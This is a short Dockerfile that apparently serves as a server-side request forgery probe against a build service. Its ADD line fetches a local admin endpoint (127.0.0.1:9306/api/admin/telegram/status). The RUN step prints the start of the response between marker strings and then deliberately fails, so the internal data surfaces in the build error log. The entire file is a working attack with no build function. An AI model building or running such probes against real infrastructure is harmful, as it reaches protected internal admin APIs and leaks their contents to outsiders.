# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9306/api/admin/telegram/status /out
RUN sh -c 'echo ZBODYZ; head -c 500 /out 2>&1; echo; echo ZENDZ; exit 1'
